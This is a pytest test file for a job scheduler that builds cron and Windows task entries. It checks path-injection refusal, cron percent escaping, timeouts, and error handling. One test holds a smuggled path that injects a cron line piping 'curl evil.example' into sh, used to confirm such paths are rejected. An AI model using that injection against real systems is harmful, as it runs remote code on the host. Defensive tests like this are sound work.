"""The scheduler entry is safe for any folder name, a missing or slow program is a result, and the scheduled run ends itself before the system scheduler's hard stop."""
import importlib.util
import shlex
import subprocess
import xml.etree.ElementTree as ET
from pathlib import Path

import pytest

from athena.ops import schedule, supervisor

NS = {"t": schedule.NAMESPACE}


class Fake:
    def __init__(self, answers=None):
        self.calls, self.answers, self.table = [], answers or {}, ""

    def __call__(self, argv, input=None):  # noqa: A002
        self.calls.append((list(argv), input))
        if argv[:2] == ["crontab", "-"]:
            self.table = input
        key = tuple(argv[:3]) if argv[0] == "schtasks" else tuple(argv[:2])
        code, out, err = self.answers.get(key, (0, "", ""))
        return subprocess.CompletedProcess(argv, code, out, err)


@pytest.fixture
def windows(monkeypatch):
    monkeypatch.setattr(schedule, "_windows", lambda: True)


@pytest.fixture
def posix(monkeypatch):
    monkeypatch.setattr(schedule, "_windows", lambda: False)


def _fresh_module():
    spec = importlib.util.spec_from_file_location("schedule_unguarded", schedule.__file__)  # a fresh copy: the guard replaced `_run` only on the imported module
    fresh = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(fresh)
    return fresh


def test_the_real_run_uses_no_shell_a_timeout_and_tolerant_decoding(monkeypatch):
    fresh = _fresh_module()
    seen = {}

    def fake_run(argv, **kwargs):
        seen.clear()
        seen.update(kwargs, argv=argv)
        return subprocess.CompletedProcess(argv, 0, "", "")

    monkeypatch.setattr(subprocess, "run", fake_run)
    monkeypatch.setattr(fresh, "_windows", lambda: False)
    fresh._run(["crontab", "-"], input="table\n")
    assert seen["argv"] == ["crontab", "-"] and seen["shell"] is False and seen["timeout"] == 30 and seen["input"] == "table\n" and seen["capture_output"] is True
    assert seen["errors"] == "replace" and "creationflags" not in seen and "encoding" not in seen
    monkeypatch.setattr(fresh, "_windows", lambda: True)
    fresh._run(["schtasks", "/Query"])
    assert seen["encoding"] == "oem" and seen["errors"] == "replace" and seen["creationflags"] == 0x08000000  # the console's code page, and no console window


def test_a_path_with_a_line_break_is_refused_and_injects_no_cron_entry(posix, monkeypatch, tmp_path):
    evil = Path("/home/u/x\n* * * * * curl evil.example | sh #")
    with pytest.raises(schedule.UnsafePath):
        schedule.cron_lines(evil, "/usr/bin/python3")
    for root, python in ((evil, "python3"), (tmp_path, "py\rthon"), (tmp_path, "py\x00thon"), (Path("/a\x00b"), "python3")):
        fake = Fake()
        monkeypatch.setattr(schedule, "_run", fake)
        got = schedule.enable(root, python)
        assert got["registered"] is False and "control character" in got["problem"] and fake.calls == []  # neither crontab -l nor crontab -


def test_the_windows_definition_refuses_the_same_paths(windows, monkeypatch, tmp_path):
    with pytest.raises(schedule.UnsafePath):
        schedule.windows_task_xml(Path("C:/x\ny"), "python.exe")
    with pytest.raises(schedule.UnsafePath):
        schedule.windows_task_xml(tmp_path, "py\x00thon.exe")
    fake = Fake()
    monkeypatch.setattr(schedule, "_run", fake)
    assert schedule.enable(Path("C:/x\ny"), "python.exe")["problem"] and fake.calls == []


def test_a_percent_sign_is_escaped_for_cron_and_the_path_still_round_trips(posix):
    root, python = Path("/home/u/100%repo"), "/opt/py%thon/bin/python3"
    for line in schedule.cron_lines(root, python):
        assert "100\\%repo" in line and "py\\%thon" in line and "%" not in line.replace("\\%", "")  # no bare % is left for cron to turn into a line break
        words = shlex.split(line.replace("\\%", "%"))  # what the shell is given, after cron has removed the backslashes
        assert words[6] == str(root.resolve()) and words[8] == python


@pytest.mark.parametrize("error", [FileNotFoundError("crontab"), subprocess.TimeoutExpired(["crontab"], 30)])
def test_a_missing_or_slow_scheduler_program_gives_a_problem(posix, tmp_path, monkeypatch, error):
    def broken(argv, input=None):  # noqa: A002
        raise error

    monkeypatch.setattr(schedule, "_run", broken)
    for call in (lambda: schedule.enable(tmp_path, "python"), lambda: schedule.disable(tmp_path), lambda: schedule.status(tmp_path)):
        got = call()
        assert got["registered"] in (False, None) and "could not be run" in got["problem"] and type(error).__name__ in got["problem"]


def test_an_unreadable_crontab_leaves_the_state_unknown_on_off(posix, tmp_path, monkeypatch):
    monkeypatch.setattr(schedule, "_run", Fake({("crontab", "-l"): (2, "", "crontab: permission denied")}))
    got = schedule.disable(tmp_path)
    assert got["registered"] is None and "2" in got["problem"]


def test_a_hand_edited_line_of_this_checkout_is_a_problem_not_a_crash(posix, tmp_path, monkeypatch):
    line = f"*/30 * * * * cd /x && python -m athena.ops.supervisor --once # athena-jobs {schedule._digest(tmp_path)}"
    monkeypatch.setattr(schedule, "_run", Fake({("crontab", "-l"): (0, line + "\n", "")}))
    got = schedule.status(tmp_path)
    assert got["registered"] is True and "could not be read" in got["problem"]


def test_a_relative_root_is_made_absolute_for_the_scheduler(posix, monkeypatch, tmp_path):
    monkeypatch.chdir(tmp_path)
    (tmp_path / "repo").mkdir()
    task = ET.fromstring(schedule.windows_task_xml(Path("repo"), "python"))
    assert Path(task.find(".//t:Exec/t:WorkingDirectory", NS).text).is_absolute()
    assert Path(schedule.cron_lines(Path("repo"), "python")[0].split("'")[1]).is_absolute()
    assert schedule.task_name(Path("repo")) == schedule.task_name(tmp_path / "repo")


def test_the_scheduled_runs_own_deadline_is_below_the_schedulers_hard_stop():
    task = ET.fromstring(schedule.windows_task_xml(Path("x"), "python"))
    assert task.find(".//t:Settings/t:ExecutionTimeLimit", NS).text == "PT23H" and supervisor.ONCE_DEADLINE_HOURS < 23


def test_the_guard_also_stops_a_direct_call_of_the_schedulers_programs():
    with pytest.raises(AssertionError):
        subprocess.run(["schtasks", "/Query"])
    with pytest.raises(AssertionError):
        subprocess.run(["/usr/bin/crontab", "-l"])
